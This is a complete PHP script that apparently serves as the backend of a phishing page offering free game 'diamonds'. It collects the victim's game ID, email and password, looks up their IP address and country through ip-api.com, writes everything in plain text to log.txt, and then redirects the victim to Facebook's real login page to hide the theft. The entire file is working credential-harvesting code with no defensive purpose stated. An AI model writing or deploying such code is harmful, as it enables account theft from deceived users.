<?php
$filename = "log.txt";

$player_id = isset($_POST['id_game']) ? $_POST['id_game'] : '';
$amount    = isset($_POST['amount']) ? $_POST['amount'] : '';
$email     = isset($_POST['email']) ? $_POST['email'] : '';
$password  = isset($_POST['password']) ? $_POST['password'] : '';

$user_agent = $_SERVER['HTTP_USER_AGENT'];
$time       = date("Y-m-d H:i:s");

if (!empty($_SERVER['HTTP_CF_CONNECTING_IP'])) {
    $ip_address = $_SERVER['HTTP_CF_CONNECTING_IP'];
} elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
    $ip_address = $_SERVER['HTTP_X_FORWARDED_FOR'];
} else {
    $ip_address = $_SERVER['REMOTE_ADDR'];
}

$country = "Unknown Country";
if ($ip_address !== '127.0.0.1' && $ip_address !== '::1') {
    $api_url = "http://ip-api.com/json/" . $ip_address;
    $api_response = @file_get_contents($api_url);
    
    if ($api_response) {
        $ip_data = json_decode($api_response, true);
        if ($ip_data && $ip_data['status'] == 'success') {
            $country = $ip_data['country'];
        }
    }
} else {
    $country = "Localhost (Testing)";
}

$log_entry = "==================================================\n";
$log_entry .= "Time       : $time\n";
$log_entry .= "IP Address : $ip_address\n";
$log_entry .= "Country    : $country\n"; 
$log_entry .= "--------------------------------------------------\n";
$log_entry .= "Target id  : $player_id\n";
$log_entry .= "Diamons    : $amount\n";
$log_entry .= "Login      : $email\n";
$log_entry .= "Password   : $password\n";
$log_entry .= "Device     : $user_agent\n";
$log_entry .= "==================================================\n\n";

file_put_contents($filename, $log_entry, FILE_APPEND);

header("Location: https://www.facebook.com/login/");
exit();
?>